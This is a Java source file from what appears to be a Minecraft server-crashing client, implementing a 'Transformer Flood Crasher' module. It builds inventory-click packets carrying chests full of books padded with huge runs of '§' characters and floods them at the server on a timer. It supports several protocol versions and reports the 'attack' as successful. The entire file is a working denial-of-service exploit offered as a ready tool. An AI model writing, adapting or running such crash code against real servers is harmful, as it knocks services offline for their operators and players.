package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtElement;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataContainer;
import us.whitedev.protocol.components.data.impl.DataWritableBookContent;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class Nova2 implements Crasher {
    private static final String METHOD_NAME = "Nova2";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        int amount = Integer.parseInt(args[4]);
        int scales = Integer.parseInt(args[5]);
        String type = args[6].toLowerCase(Locale.ROOT);
        long threadSleep = Long.parseLong(args[7]);
        int loopAmount = Integer.parseInt(args[8]);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        if (executorService != null && !executorService.isShutdown()) {
            executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        final ClickSlotC2SPacket nbtPacket;
        final PacketContainerClick dataPacket;
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            nbtPacket = null;
            dataPacket = getDataChestPacket(size, amount, scales, type, protocol);
        } else {
            dataPacket = null;
            nbtPacket = getNBTChestPacket(size, amount, scales, type);
        }

        AtomicInteger check = new AtomicInteger(0);
        executorService = Executors.newSingleThreadScheduledExecutor();
        executorService.scheduleAtFixedRate(() -> {
            if (!enabled || check.get() == loopAmount ||
                    mc.getNetworkHandler() == null || !mc.getNetworkHandler().getConnection().isOpen()) {
                executorService.shutdown();
                setEnabled(false);
                msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
            } else {
                if (dataPacket != null) PacketCodec.sendPacket(dataPacket, packets);
                else for (int i = 0; i < packets; i++) PacketHelper.send(nbtPacket);
            }
            check.getAndIncrement();
        }, 0, threadSleep, TimeUnit.MILLISECONDS);
    }

    private ClickSlotC2SPacket getNBTChestPacket(int size, int amount, int scales, String type) {
        NbtString pageTag = NbtString.of("§".repeat(size));
        NbtList pagesTag = new NbtList();
        for (int i = 0; i < amount; ++i) pagesTag.add(pageTag);
        NbtCompound bookTag = new NbtCompound();
        bookTag.put("pages", pagesTag);
        bookTag.putString("author", "madeq");
        bookTag.putString("title", "sigma");

        NbtList chestItemsTag = new NbtList();
        for (int i = 0; i <= scales; i++) {
            NbtCompound itemTag = new NbtCompound();
            itemTag.putByte("Slot", (byte) i);
            itemTag.putString("id", type.equals("default") ? "minecraft:writable_book" : "minecraft:written_book");
            itemTag.putByte("Count", (byte) 1);
            itemTag.put("tag", bookTag);
            chestItemsTag.add(itemTag);
        }

        NbtCompound blockEntityTag = new NbtCompound();
        blockEntityTag.put("Items", chestItemsTag);
        NbtCompound chestTag = new NbtCompound();
        chestTag.put("BlockEntityTag", blockEntityTag);

        ItemStack itemStack = new ItemStack(Items.TRAPPED_CHEST);
        itemStack.setNbt(chestTag);
        return new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.QUICK_MOVE, itemStack, new Int2ObjectOpenHashMap<>());
    }

    private PacketContainerClick getDataChestPacket(int size, int amount, int scales, String type, int protocol) {
        String text = "§".repeat(size);
        us.whitedev.protocol.components.objects.ItemStack itemStack;
        if (type.equals("default")) {
            List<Filterable<String>> pagesList = new ArrayList<>();
            for (int i = 0; i < amount; i++) pagesList.add(new Filterable<>(text, null));
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataWritableBookContent(pagesList));
            itemStack = new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITABLE_BOOK.getId(protocol), 1, dataComponents);
        } else {
            NbtCompound pageText = bypassHelper.convert(text);
            List<Filterable<NbtElement>> pagesList = new ArrayList<>();
            for (int i = 0; i < amount; i++) pagesList.add(new Filterable<>(pageText, null));
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataWrittenBookContent(new Filterable<>("madeq", null), "0whitedev", 1, pagesList, true));
            itemStack = new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITTEN_BOOK.getId(protocol), 1, dataComponents);
        }
        List<us.whitedev.protocol.components.objects.ItemStack> itemStacks = new ArrayList<>();
        for (int i = 0; i < scales; i++) itemStacks.add(itemStack);
        DataComponents dataComponents = new DataComponents();
        dataComponents.put(new DataContainer(itemStacks));
        us.whitedev.protocol.components.objects.ItemStack chestStack =
                new us.whitedev.protocol.components.objects.ItemStack(ItemType.CHEST.getId(protocol), 1, dataComponents);
        return new PacketContainerClick(protocol, 0, 1, 10,
                PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                chestStack, new Int2ObjectArrayMap<>());
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[10], size[100], amount[100], scales[100], type[default], sleep[100], loops[10]"; }
    @Override public String getDescription() { return "Transformer Flood Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Amount", OptionType.INTEGER),
            new OptionUtil("Scales", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Default","Saved"}),
            new OptionUtil("Thread Sleep", OptionType.INTEGER),
            new OptionUtil("Loop Amount", OptionType.INTEGER)
        );
    }
}
